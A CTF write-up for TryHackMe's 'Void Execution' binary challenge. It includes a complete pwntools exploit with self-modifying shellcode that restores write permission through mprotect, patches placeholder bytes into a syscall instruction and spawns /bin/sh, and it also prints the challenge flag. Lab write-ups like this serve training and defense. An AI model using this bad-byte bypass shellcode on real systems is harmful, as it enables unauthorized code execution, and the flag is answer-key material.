---
tags:
  - CTF
  - TryHackMe
  - writeup
  - binary-exploitation
  - shellcode
  - self-modifying-code
  - mprotect
  - bad-bytes
  - pwntools
  - ghidra
  - reverse-engineering
difficulty: Medium
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{a_void_in_the_memory_c0de}"
---

# Void Execution — TryHackMe

---

## Summary

Advanced binary exploitation challenge from the Hackfinity Battle CTF. A 64-bit ELF binary (`voidexec`) allocates executable memory at `0xc0de0000`, reads 100 bytes of user shellcode, filters for forbidden bytes (`0x0F` from `syscall` and `0xCD 0x80` from `int 0x80`), then marks the memory execute-only before jumping to it. The exploit uses self-modifying shellcode: first calling `mprotect()` (via PIE-relative addressing through `r13`) to restore write permissions, then using `inc` instructions to patch placeholder bytes into a valid `syscall` instruction at runtime, bypassing the forbidden byte filter.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{a_void_in_the_memory_c0de}` |

---

## Binary Analysis

### Security Protections

```bash
checksec voidexec
```

```
NX:    enabled   (no execute on stack)
PIE:   enabled   (addresses randomized)
```

### Program Flow (Ghidra/Decompilation)

1. **mmap()** — Allocates 100 bytes at `0xc0de0000` with RWX permissions
2. **read()** — Reads 100 bytes of user input into this region
3. **forbidden()** — Scans for bad bytes, exits if found
4. **mprotect()** — Changes region to execute-only (removes write)
5. **Jump** — Executes the shellcode

### Forbidden Byte Filter

```c
for (i = 0; i <= 0x62; i++) {
    if (buf[i] == 0x0F ||                    // blocks syscall (0x0F 0x05)
        (buf[i] == 0xCD && buf[i+1] == 0x80)) // blocks int 0x80
    {
        puts("Forbidden!");
        return 1;
    }
}
```

Both `syscall` (`0x0F 0x05`) and `int 0x80` (`0xCD 0x80`) are blocked. Without either, you cannot invoke the kernel for `execve()`.

---

## Step 1 — PIE Bypass via r13 Register

The binary is PIE-enabled, so absolute addresses are randomized. However, at the point the shellcode executes, `r13` holds the address of `main()`. This allows calculating the address of any function in the binary:

```
mprotect_plt = r13 - main_offset + mprotect_plt_offset
```

Extract offsets from the binary:

```bash
# Using pwntools
from pwn import *
e = ELF('./voidexec')
main_offset = e.sym['main']         # e.g., 0x12eb
mprotect_offset = e.plt['mprotect'] # e.g., 0x1100
```

---

## Step 2 — Self-Modifying Shellcode

### The Strategy

1. Use `r13` to calculate `mprotect()` address
2. Call `mprotect(0xc0de0000, 100, 7)` to make shellcode region RWX again
3. Set up `execve("/bin/sh", NULL, NULL)` 
4. Place **placeholder bytes** (`0x0E, 0x04`) where `syscall` should go
5. Use `inc byte ptr` to patch `0x0E → 0x0F` and `0x04 → 0x05` at runtime
6. Execute the now-valid `syscall` instruction

### Exploit Script

```python
from pwn import *

target = remote("<TARGET_IP>", 9008)
context.arch = 'amd64'

e = ELF('./voidexec')
main_offset = e.sym['main']
mprotect_offset = e.plt['mprotect']

shellcode = asm(f"""
    /* Step 1: Call mprotect to restore write permissions */
    lea rbx, [r13 - {main_offset} + {mprotect_offset}]
    mov rdi, 0xc0de0000       /* address */
    mov rsi, 0x64             /* length: 100 bytes */
    mov rdx, 0x7              /* PROT_READ|WRITE|EXEC */
    call rbx

    /* Step 2: Setup execve("/bin/sh", NULL, NULL) */
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 0x3b             /* syscall number: execve */
    mov rdi, 0x68732f6e69622f /* "/bin/sh" in little-endian */
    push rdi
    mov rdi, rsp

    /* Step 3: Self-modify placeholder into syscall */
    inc byte ptr [rip + syscall_loc]
    inc byte ptr [rip + syscall_loc + 1]
syscall_loc:
    .byte 0x0e, 0x04          /* becomes 0x0f, 0x05 = syscall */
""")

print(f"[+] Shellcode length: {len(shellcode)} bytes")
target.recvuntil(b'Send to void execution: ')
target.sendline(shellcode)
target.interactive()
```

```bash
$ cat /root/flag.txt
THM{a_void_in_the_memory_c0de}
```

---

## Attack Chain Summary

```
voidexec binary → mmap 0xc0de0000 (RWX) → read 100 bytes shellcode
  → forbidden() blocks 0x0F (syscall) and 0xCD 0x80 (int 0x80)
  → mprotect() removes write permission → executes shellcode
  → Shellcode: r13 → calculate mprotect PLT address
  → mprotect(0xc0de0000, 100, RWX) → restore write permissions
  → inc byte ptr patches 0x0E,0x04 → 0x0F,0x05 (syscall)
  → execve("/bin/sh") → shell → flag
```

---

## Key Concepts

**Self-Modifying Shellcode**

When specific instruction bytes are forbidden in the input, self-modifying code provides a bypass. The shellcode is submitted with placeholder bytes that pass the filter, then modifies its own instructions in memory at runtime before they execute. In this case, `0x0E 0x04` (harmless) is incremented to `0x0F 0x05` (`syscall`) using `inc byte ptr`. This requires the memory to be writable at the time of modification, which is why `mprotect()` must be called first.

**mprotect() for Runtime Permission Changes**

`mprotect()` changes the access protections of memory pages. The binary uses it defensively (removing write permissions after loading shellcode), but the attacker uses it offensively (restoring write permissions to enable self-modification). This is a common pattern in binary exploitation: turning defensive mechanisms into offensive tools. The `mprotect` PLT entry is reachable because `r13` leaks the binary's base address at runtime.

**PIE Bypass via Register Leaks**

Position Independent Executables randomize all code addresses, but registers may hold known function pointers at specific execution points. If `r13` holds `main()` at the time shellcode runs, the attacker can calculate any function's address using `lea rbx, [r13 - main_offset + target_offset]`. This eliminates the need for information leaks typically required in PIE exploitation.

**Bad Byte Filtering in Shellcode**

Real-world shellcode often faces byte restrictions: null bytes (`0x00`) break string operations, newlines (`0x0A`) break line-based input, and specific instruction bytes may be filtered. Techniques to bypass bad byte filters include: encoding/decoding stubs, self-modifying code, instruction substitution (using alternative opcodes), and multi-stage loaders that fetch unrestricted second-stage payloads.

---

## Lessons Learned

1. **Bad byte filters that block syscall instructions are bypassable with self-modifying code.** Filtering `0x0F` blocks `syscall` at input time, but if the shellcode can modify itself after the filter runs, it can reconstruct the blocked instruction in memory. The filter only checks input, not runtime state.

2. **mprotect() is both a defensive and offensive primitive.** Defensively, it enforces W^X (write XOR execute). Offensively, if an attacker can call it, they can grant any memory region any permission. Control over `mprotect()` effectively defeats NX/DEP protections.

3. **Register state at shellcode execution time leaks valuable addresses.** Even with PIE and ASLR, if any register contains a known binary address, the attacker can calculate the addresses of all functions in the binary. Zeroing registers before transferring control to untrusted code is a defense (but rarely implemented).

4. **100 bytes is enough for a full exploit.** The shellcode for mprotect + execve + self-modification fits well within the 100-byte constraint. Modern shellcode is compact. `pwntools` assembly makes crafting and sizing shellcode trivial.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `checksec` | Binary security protection analysis |
| Ghidra | Reverse engineering / decompilation |
| `pwntools` | Exploit development, shellcode assembly, remote interaction |
| `nc` (netcat) | Initial connection testing |

---

*TryHackMe — Void Execution | Pwned*
